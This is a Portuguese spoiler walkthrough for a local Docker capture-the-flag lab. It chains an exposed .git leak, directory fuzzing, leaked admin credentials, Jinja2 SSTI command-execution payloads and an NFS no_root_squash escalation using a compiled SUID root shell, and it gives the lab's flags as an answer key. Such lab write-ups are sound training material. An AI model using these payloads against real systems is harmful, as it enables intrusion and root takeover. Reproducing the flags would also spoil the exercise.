# Dog Ville — Solução (spoiler)

> **Spoiler:** este arquivo contém a resolução completa. Pare aqui se quiser
> resolver sozinho.

Cenário: host `web01` com site institucional (localhost), loja
(`bestbuy.dogville.local`), agenda (`schedule.dogville.local`) e um NFS legado.
Objetivo: shell na loja e escalar até `root`.

## 0. Preparação

```bash
# /etc/hosts
echo '127.0.0.1 localhost bestbuy.dogville.local schedule.dogville.local' | sudo tee -a /etc/hosts

docker compose up -d --build
docker compose ps          # aguarde db (healthy) e nfs (healthy)
```

## 1. Git exposto no site institucional

O site em `localhost:8080` foi publicado com o diretório `.git` acessível.

```bash
curl -s http://localhost:8080/.git/HEAD
# ref: refs/heads/master
```

Clone o repositório exposto (HTTP "burro") e inspecione o histórico:

```bash
git clone http://localhost:8080/.git /tmp/dvleak
cd /tmp/dvleak
git log --oneline
# 84a212e Remove arquivos internos antes de publicar
# f829f58 Site institucional + config de deploy dos vhosts
```

O commit antigo ainda contém os arquivos internos removidos antes do deploy:

```bash
git show --stat HEAD~1
git show HEAD~1:deploy/nginx/dogville.conf
git show HEAD~1:docs/internal-notes.md
```

**Evidência:** o `nginx.conf` revela os vhosts:

```
server_name bestbuy.dogville.local;   # proxy_pass http://bestbuy:5001
server_name schedule.dogville.local;  # proxy_pass http://schedule:5002
```

E as notas internas revelam endpoints (`/api/products`, `/login`,
`/api/appointments`).

> Alternativa sem `git clone`: use `git-dumper http://localhost:8080/.git /tmp/dvleak`.

## 2. Fuzzing da agenda → credenciais da loja

O endpoint `/staff` não aparece no `robots.txt` nem está linkado nas páginas; ele é
descoberto por fuzzing de diretórios com uma wordlist comum:

```bash
ffuf -u http://localhost:8080/FUZZ \
     -H 'Host: schedule.dogville.local' \
     -w /usr/share/wordlists/dirb/common.txt -fc 404
```

A página `/staff` expõe uma anotação interna com as credenciais do painel da loja:

```bash
curl -s -H 'Host: schedule.dogville.local' http://localhost:8080/staff
```

**Evidência:** apenas usuário e senha:

```
admin / D0gV1ll3_Adm1n!
```

## 3. Painel administrativo da loja

```bash
curl -s -H 'Host: bestbuy.dogville.local' http://localhost:8080/robots.txt
# User-agent: *
# Disallow: /store-console-73fa
```

Acesse `http://bestbuy.dogville.local:8080/store-console-73fa` e autentique com
`admin` / `D0gV1ll3_Adm1n!`.

**Evidência:** dashboard responde `Olá, Administrador`.

## 4. SSTI na edição de perfil → shell `www-data`

Em **Editar perfil** (`/store-console-73fa/profile`), o campo **Bio** é renderizado
como template Jinja2. Teste de avaliação:

```
{{7*7}}
```

Salve e volte ao dashboard: a bio exibe `49`.

Execução de comandos:

```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

**Evidência:** `uid=33(www-data) gid=33(www-data)`.

Flag de usuário:

```
{{ cycler.__init__.__globals__.os.popen('cat /home/www-data/user.txt').read() }}
```

```
flag{d0gv1ll3_sh3ll_4s_www_d4t4}
```

## 5. Escalação via NFS com `no_root_squash`

Do shell `www-data`, enumere os mounts:

```
{{ cycler.__init__.__globals__.os.popen('mount | grep nfs').read() }}
```

Saída relevante:

```
nfs:/ on /srv/nfs-share type nfs4 (rw,...,vers=4.2,...)
```

O share está montado no container. O arquivo de notas confirma a configuração
insegura:

```
{{ cycler.__init__.__globals__.os.popen('cat /srv/nfs-share/backup-notes.txt').read() }}
# ... o /etc/exports ainda está com no_root_squash ...
```

Como o export usa `no_root_squash`, um cliente `root` pode gravar arquivos
pertencentes a `root` no share. Monte o export a partir da sua máquina (root) e
crie um binário SUID estático:

```bash
sudo apt install -y nfs-common gcc libc6-dev   # se necessário

sudo mkdir -p /mnt/dv
sudo mount -t nfs4 127.0.0.1:/ /mnt/dv

cat > /tmp/rb.c <<'EOF'
#include <unistd.h>
int main(int argc, char **argv){
    setgid(0); setuid(0);
    if (argc > 2 && argv[1][0] == '-' && argv[1][1] == 'c') {
        execl("/bin/sh", "sh", "-p", "-c", argv[2], (char *)0);
    } else {
        execl("/bin/sh", "sh", "-p", (char *)0);
    }
    return 0;
}
EOF

gcc -static -o /mnt/dv/rootbash /tmp/rb.c
sudo chown root:root /mnt/dv/rootbash
sudo chmod 4755 /mnt/dv/rootbash
ls -ln /mnt/dv/rootbash     # -rwsr-xr-x 1 0 0 ...
```

O binário aparece imediatamente no mount do container (`/srv/nfs-share`).
Execute-o pelo SSTI:

```
{{ cycler.__init__.__globals__.os.popen('/srv/nfs-share/rootbash -c "id; cat /root/flag.txt"').read() }}
```

**Evidência:** `uid=0(root)` e a flag de root:

```
flag{d0gv1ll3_n0_r00t_squ4sh_r00t}
```

## Resumo da cadeia

| Etapa | Vulnerabilidade | Evidência |
|-------|-----------------|-----------|
| 1 | `.git` exposto | `git show HEAD~1:deploy/nginx/dogville.conf` → vhosts |
| 2 | fuzzing encontra `/staff` | credenciais `admin` da loja |
| 3 | `robots.txt` revela painel | login em `/store-console-73fa` |
| 4 | SSTI na bio do perfil | `{{7*7}}` → `49`; `id` → `www-data` |
| 5 | NFS `no_root_squash` | SUID root → `flag{...root}` |

## Limpeza

```bash
docker compose down -v
```
